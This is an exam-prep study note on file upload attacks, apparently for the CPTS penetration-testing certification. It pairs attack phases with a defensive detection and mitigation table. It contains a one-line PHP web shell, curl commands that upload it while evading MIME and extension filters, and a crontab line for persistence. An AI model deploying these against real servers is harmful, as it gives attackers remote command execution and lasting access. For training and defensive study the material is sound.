---
tags:
  - cpts
  - penetration-testing
  - "file-upload-attacks"
date: "{{DATE}}"
status: complete
difficulty: intermediate

---

# File Upload Attacks

> **🎯 Objective:** Understand file upload vulnerabilities, exploitation techniques, and defensive measures.

---

## 📋 Overview

File upload attacks occur when web applications allow users to upload files without proper validation and sanitization. These vulnerabilities can lead to remote code execution (RCE), persistent backdoor access via web shells, data exfiltration, lateral movement, and website defacement.

**Key Concepts:**
- Unrestricted file uploads
- Client-side vs server-side validation
- MIME type and extension mismatches
- Path traversal

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sC -sV <TARGET_IP>
```

### Service-Specific Enumeration
```bash
curl -X POST -F "file=@shell.php" http://<TARGET_IP>/upload/
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Unrestricted file upload | Remote Code Execution (RCE) | High |
| Client-side validation only | Bypassable with Burp Suite or DevTools manipulation | Medium |
| Inadequate server-side validation | Weak filtering mechanisms | High |
| File type confusion | MIME type and extension mismatches | Medium |
| Path traversal | Directory traversal via filename manipulation | High |

### Misconfiguration Checklist
- [ ] Unrestricted file upload forms
- [ ] Client-side validation only (JavaScript-based)
- [ ] Inadequate server-side validation
- [ ] File type confusion due to MIME/extension mismatch

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Basic Web Shell Deployment
```bash
# Upload PHP web shell using curl
curl -X POST -F "file=@shell.php" http://<TARGET_IP>/upload/

# Example PHP Web Shell (Basic)
<?php system($_REQUEST['cmd']); ?>
```

### Attack Vector 2: Client-Side Validation Bypass
```bash
# Intercept and modify requests with Burp Suite
burpsuite

# Use DevTools to bypass client-side validation
curl -X POST -H "Content-Type: image/jpeg" -F "file=@shell.php" http://<TARGET_IP>/upload/
```

### Attack Vector 3: Advanced Bypass Techniques
```bash
# Extension fuzzing and blacklist bypass techniques
curl -X POST -F "file=@shell.php.jpg" http://<TARGET_IP>/upload/

# Content-Type manipulation to bypass MIME filtering
curl -X POST -H "Content-Type: image/jpeg" -F "file=@shell.php" http://<TARGET_IP>/upload/
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Execute commands on the server via web shell
curl -X POST -d "cmd=whoami" http://<TARGET_IP>/shell.php
```

### Persistence & Lateral Movement
```bash
# Create a cron job for persistence
echo "* * * * * /usr/bin/php /var/www/html/shell.php > /dev/null 2>&1" | crontab -
```

---

## 🗺️ Exam Mental Model

```text
File Upload Attacks -> Unrestricted File Uploads -> Client-Side Validation Bypass -> Server-Side Validation Evasion -> Advanced Techniques (XXE, XSS)
```

> [!SUCCESS] File Upload Rule of Thumb
> Always check for unrestricted file upload forms and validate both client-side and server-side configurations.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Unrestricted file uploads | Monitor HTTP POST requests with large payloads | Implement strict file type whitelisting |
| Client-side validation bypass | Use Burp Suite or DevTools to intercept and modify requests | Enforce server-side validation |
| Inadequate server-side validation | Analyze uploaded files for malicious content | Verify MIME types and extensions |
| File type confusion | Check for mismatched MIME/extension pairs | Implement strict file type whitelisting |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Unrestricted file uploads can lead to RCE.
> 2. Client-side validation is easily bypassable with Burp Suite or DevTools.
> 3. Server-side validation must be comprehensive and strict.

---

## 🔗 Related Topics

- [[CPTS-PREP-OFFSec/shells-payloads/web-shells]]
- [[client-side-validation]]
- [[server-side-validation]]

---

## 🧪 Practice

- [ ] HTB Room: File Upload Attacks
- [ ] CTF Challenge: Unrestricted File Uploads
- [ ] Reproduce exploit manually without tools